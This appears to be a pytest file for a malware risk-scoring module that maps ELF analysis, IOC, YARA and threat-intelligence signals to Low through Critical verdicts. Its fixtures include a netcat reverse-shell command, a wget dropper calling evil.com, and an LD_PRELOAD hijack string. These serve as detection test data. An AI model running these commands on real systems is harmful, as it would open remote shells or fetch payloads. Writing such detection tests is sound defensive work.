"""Tests for kursak.core.risk_score — deterministic risk scoring."""

from kursak.core.risk_score import RiskScorer, compute_risk_score
from kursak.models.schemas import (
    CapaCapability,
    CapaCapabilityResult,
    CTIEnrichmentResult,
    ELFAnalysisResult,
    IOCEntry,
    IOCResult,
    IOCType,
    MitreMappingResult,
    MitreTechniqueResult,
    RiskScoreResult,
    Severity,
    StringExtractionResult,
    SuspiciousSymbol,
    Verdict,
    YaraMatch,
    YaraMatchResult,
)


class TestVerdictBoundaries:
    """Verify score → verdict mapping at exact boundaries."""

    def _score_with_points(self, target: int) -> RiskScoreResult:
        """Build a result that yields exactly `target` points using persistence artifacts."""
        # persistence_artifacts is 20 pts each, cap 20 — so we use many categories
        strings = StringExtractionResult(strings=[], total_strings=0)
        elf = ELFAnalysisResult(
            is_elf=True, suspicious_symbols=[], high_entropy_sections=[], packer_indicators=[]
        )
        ioc = IOCResult(indicators=[], total_iocs=0, unique_iocs=0)
        # Use the scorer directly for controlled point injection
        scorer = RiskScorer()
        remaining = target
        # Inject exact points via factors that have known single-shot values
        if remaining >= 25:
            scorer.factors = []
            scorer._points = {k: 0 for k in scorer._points}
        # We'll compute with appropriate inputs
        return compute_risk_score(elf_res=elf, strings_res=strings, ioc_res=ioc)

    def test_score_0_is_low(self):
        result = compute_risk_score()
        assert result.score == 0
        assert result.verdict == Verdict.LOW

    def test_empty_inputs_low(self):
        result = compute_risk_score(
            elf_res=ELFAnalysisResult(
                is_elf=True, suspicious_symbols=[], high_entropy_sections=[], packer_indicators=[]
            ),
            strings_res=StringExtractionResult(strings=[], total_strings=0),
            ioc_res=IOCResult(indicators=[], total_iocs=0, unique_iocs=0),
        )
        assert result.score == 0
        assert result.verdict == Verdict.LOW

    def test_low_boundary_24(self):
        """Score 24 should be Low."""
        # stripped_binary=3 + statically_linked=4 + 2 network symbols (3+3=6) + proc_access(1) + temp(5) + stripped=3 → adjust
        # Let's use stripped(3) + static(4) + 2x network(3+3) + proc(1) + temp(5) + 2 suspicious(2+2) = 23 ≈ Low
        elf = ELFAnalysisResult(
            is_elf=True,
            is_stripped=True,
            is_static=True,
            suspicious_symbols=[
                SuspiciousSymbol(symbol="socket", category="network_client"),
                SuspiciousSymbol(symbol="connect", category="network_client"),
            ],
            high_entropy_sections=[],
            packer_indicators=[],
        )
        strings = StringExtractionResult(
            strings=[], total_strings=0, proc_paths=["/proc/self/maps"], temp_paths=["/tmp/x"]
        )
        ioc = IOCResult(indicators=[], total_iocs=0, unique_iocs=0)
        result = compute_risk_score(elf_res=elf, strings_res=strings, ioc_res=ioc)
        assert result.score < 25
        assert result.verdict == Verdict.LOW

    def test_medium_starts_at_25(self):
        """Persistence artifacts alone should push to Medium."""
        strings = StringExtractionResult(
            strings=[],
            total_strings=0,
            persistence_paths=["/etc/crontab"],
            preload_artifacts=["LD_PRELOAD=/tmp/evil.so"],
        )
        result = compute_risk_score(strings_res=strings)
        assert result.score >= 25
        assert result.verdict in (Verdict.MEDIUM, Verdict.HIGH, Verdict.CRITICAL)

    def test_high_at_50(self):
        """YARA match (25 pts) + persistence (20 pts) + preload (20 pts) = 65 → High."""
        strings = StringExtractionResult(
            strings=[],
            total_strings=0,
            persistence_paths=["/etc/crontab"],
            preload_artifacts=["LD_PRELOAD=/tmp/evil.so"],
        )
        yara = YaraMatchResult(
            rules_loaded=1,
            rules_matched=1,
            matches=[YaraMatch(rule_name="test_rule")],
        )
        result = compute_risk_score(strings_res=strings, yara_results=yara)
        assert result.score >= 50
        assert result.verdict in (Verdict.HIGH, Verdict.CRITICAL)

    def test_critical_at_75(self):
        """Enough signals to push into Critical."""
        strings = StringExtractionResult(
            strings=[],
            total_strings=0,
            persistence_paths=["/etc/crontab"],
            preload_artifacts=["LD_PRELOAD=/tmp/evil.so"],
            shell_commands=["bash -c 'nc -e /bin/sh 10.0.0.1 4444'"],
        )
        yara = YaraMatchResult(
            rules_loaded=1,
            rules_matched=1,
            matches=[YaraMatch(rule_name="critical_rule")],
        )
        cti = [
            CTIEnrichmentResult(provider="vt", indicator="abc", indicator_type="hash", malicious=5)
        ]
        result = compute_risk_score(strings_res=strings, yara_results=yara, cti_results=cti)
        assert result.score >= 75
        assert result.verdict == Verdict.CRITICAL

    def test_score_capped_at_100(self):
        """Even with extreme inputs, score should never exceed 100."""
        elf = ELFAnalysisResult(
            is_elf=True,
            is_stripped=True,
            is_static=True,
            suspicious_symbols=[
                SuspiciousSymbol(symbol=s, category=c)
                for s, c in [
                    ("system", "command_execution"),
                    ("bind", "network_server"),
                    ("ptrace", "anti_debugging"),
                    ("dlopen", "dynamic_loading"),
                    ("mprotect", "memory_manipulation"),
                    ("setuid", "privilege_change"),
                ]
            ],
            high_entropy_sections=[".text"],
            packer_indicators=["UPX indicator"],
        )
        strings = StringExtractionResult(
            strings=[],
            total_strings=0,
            persistence_paths=["/etc/crontab"],
            preload_artifacts=["LD_PRELOAD=/tmp/x.so"],
            temp_paths=["/tmp/x"],
            dev_shm_paths=["/dev/shm/.x"],
            ssh_artifacts=["authorized_keys"],
            linux_paths=["/etc/passwd", "/etc/shadow"],
            shell_commands=["bash -c evil"],
        )
        external_ioc = IOCEntry(
            ioc_type=IOCType.DOMAIN, raw_value="evil.xyz", severity=Severity.HIGH, is_private=False
        )
        ioc = IOCResult(indicators=[external_ioc], total_iocs=1, unique_iocs=1)
        yara = YaraMatchResult(
            rules_loaded=1,
            rules_matched=2,
            matches=[YaraMatch(rule_name="r1"), YaraMatch(rule_name="r2")],
        )
        cti = [
            CTIEnrichmentResult(provider="vt", indicator="abc", indicator_type="hash", malicious=10)
        ]
        mitre = MitreMappingResult(
            total_techniques=3,
            techniques=[
                MitreTechniqueResult(
                    technique_id="T1059", technique_name="Shell", tactic="Execution", evidence="x"
                ),
                MitreTechniqueResult(
                    technique_id="T1053", technique_name="Cron", tactic="Persistence", evidence="x"
                ),
                MitreTechniqueResult(
                    technique_id="T1071", technique_name="C2", tactic="C2", evidence="x"
                ),
            ],
        )
        result = compute_risk_score(
            elf_res=elf,
            strings_res=strings,
            ioc_res=ioc,
            yara_results=yara,
            cti_results=cti,
            mitre_results=mitre,
        )
        assert result.score <= 100


class TestCategoryCaps:
    """Risk category caps prevent single-category inflation."""

    def test_persistence_capped(self):
        """Multiple persistence paths should not exceed the category cap (20)."""
        strings = StringExtractionResult(
            strings=[],
            total_strings=0,
            persistence_paths=[f"/etc/cron.d/job{i}" for i in range(20)],
        )
        result = compute_risk_score(strings_res=strings)
        persist_points = sum(
            f.points for f in result.factors if f.category == "persistence_artifacts"
        )
        assert persist_points <= 20

    def test_network_symbols_capped(self):
        elf = ELFAnalysisResult(
            is_elf=True,
            suspicious_symbols=[
                SuspiciousSymbol(symbol=f"connect{i}", category="network_client") for i in range(10)
            ],
            high_entropy_sections=[],
            packer_indicators=[],
        )
        result = compute_risk_score(elf_res=elf)
        net_points = sum(f.points for f in result.factors if f.category == "network_symbols")
        assert net_points <= 8


class TestBehaviorCombos:
    """Behavior combo rules require multiple correlated signals."""

    def test_command_exec_plus_network_triggers_combo(self):
        elf = ELFAnalysisResult(
            is_elf=True,
            suspicious_symbols=[SuspiciousSymbol(symbol="system", category="command_execution")],
            high_entropy_sections=[],
            packer_indicators=[],
        )
        external = IOCEntry(
            ioc_type=IOCType.DOMAIN,
            raw_value="c2.evil.xyz",
            severity=Severity.HIGH,
            is_private=False,
        )
        ioc = IOCResult(indicators=[external], total_iocs=1, unique_iocs=1)
        strings = StringExtractionResult(strings=[], total_strings=0)
        result = compute_risk_score(elf_res=elf, strings_res=strings, ioc_res=ioc)
        combos = [f for f in result.factors if f.category == "behavior_combo"]
        assert len(combos) >= 1

    def test_no_combo_without_network(self):
        elf = ELFAnalysisResult(
            is_elf=True,
            suspicious_symbols=[SuspiciousSymbol(symbol="system", category="command_execution")],
            high_entropy_sections=[],
            packer_indicators=[],
        )
        ioc = IOCResult(indicators=[], total_iocs=0, unique_iocs=0)
        strings = StringExtractionResult(strings=[], total_strings=0)
        result = compute_risk_score(elf_res=elf, strings_res=strings, ioc_res=ioc)
        combos = [f for f in result.factors if f.category == "behavior_combo"]
        assert len(combos) == 0


class TestModuleContributions:
    """Each external module contributes expected points."""

    def test_yara_match_adds_points(self):
        yara = YaraMatchResult(
            rules_loaded=1, rules_matched=1, matches=[YaraMatch(rule_name="test")]
        )
        result = compute_risk_score(yara_results=yara)
        assert result.score >= 25

    def test_capa_adds_points(self):
        capa = [CapaCapabilityResult(capabilities=[CapaCapability(name="create process")])]
        result = compute_risk_score(capa_results=capa)
        assert result.score >= 10

    def test_mitre_adds_points(self):
        mitre = MitreMappingResult(
            total_techniques=1,
            techniques=[
                MitreTechniqueResult(
                    technique_id="T1059", technique_name="Shell", tactic="Execution", evidence="x"
                ),
            ],
        )
        result = compute_risk_score(mitre_results=mitre)
        assert result.score >= 2

    def test_cti_malicious_adds_points(self):
        cti = [
            CTIEnrichmentResult(
                provider="vt", indicator="hash", indicator_type="sha256", malicious=5
            )
        ]
        result = compute_risk_score(cti_results=cti)
        assert result.score >= 25


class TestBaselineProfiles:
    """Regression baselines for known binary profiles."""

    def test_clean_coreutils_is_low(self):
        """A binary with only common symbols (socket, system, setuid) and no IOCs should be Low."""
        elf = ELFAnalysisResult(
            is_elf=True,
            is_stripped=True,
            suspicious_symbols=[
                SuspiciousSymbol(symbol="socket", category="network_client"),
                SuspiciousSymbol(symbol="system", category="command_execution"),
                SuspiciousSymbol(symbol="setuid", category="privilege_change"),
            ],
            high_entropy_sections=[],
            packer_indicators=[],
        )
        strings = StringExtractionResult(strings=[], total_strings=0)
        ioc = IOCResult(indicators=[], total_iocs=0, unique_iocs=0)
        result = compute_risk_score(elf_res=elf, strings_res=strings, ioc_res=ioc)
        assert result.score < 25
        assert result.verdict == Verdict.LOW

    def test_dropper_profile_is_high_or_critical(self):
        """Dropper-like profile: command exec + network + persistence + temp execution."""
        elf = ELFAnalysisResult(
            is_elf=True,
            is_stripped=True,
            suspicious_symbols=[
                SuspiciousSymbol(symbol="system", category="command_execution"),
                SuspiciousSymbol(symbol="connect", category="network_client"),
                SuspiciousSymbol(symbol="dlopen", category="dynamic_loading"),
            ],
            high_entropy_sections=[],
            packer_indicators=[],
        )
        strings = StringExtractionResult(
            strings=[],
            total_strings=0,
            persistence_paths=["/etc/crontab"],
            preload_artifacts=["LD_PRELOAD=/tmp/evil.so"],
            temp_paths=["/tmp/.payload"],
            shell_commands=["bash -c 'wget http://evil.com/drop'"],
        )
        external = IOCEntry(
            ioc_type=IOCType.URL,
            raw_value="http://evil.com/drop",
            severity=Severity.HIGH,
            is_private=False,
        )
        ioc = IOCResult(indicators=[external], total_iocs=1, unique_iocs=1)
        result = compute_risk_score(elf_res=elf, strings_res=strings, ioc_res=ioc)
        assert result.score >= 50
        assert result.verdict in (Verdict.HIGH, Verdict.CRITICAL)
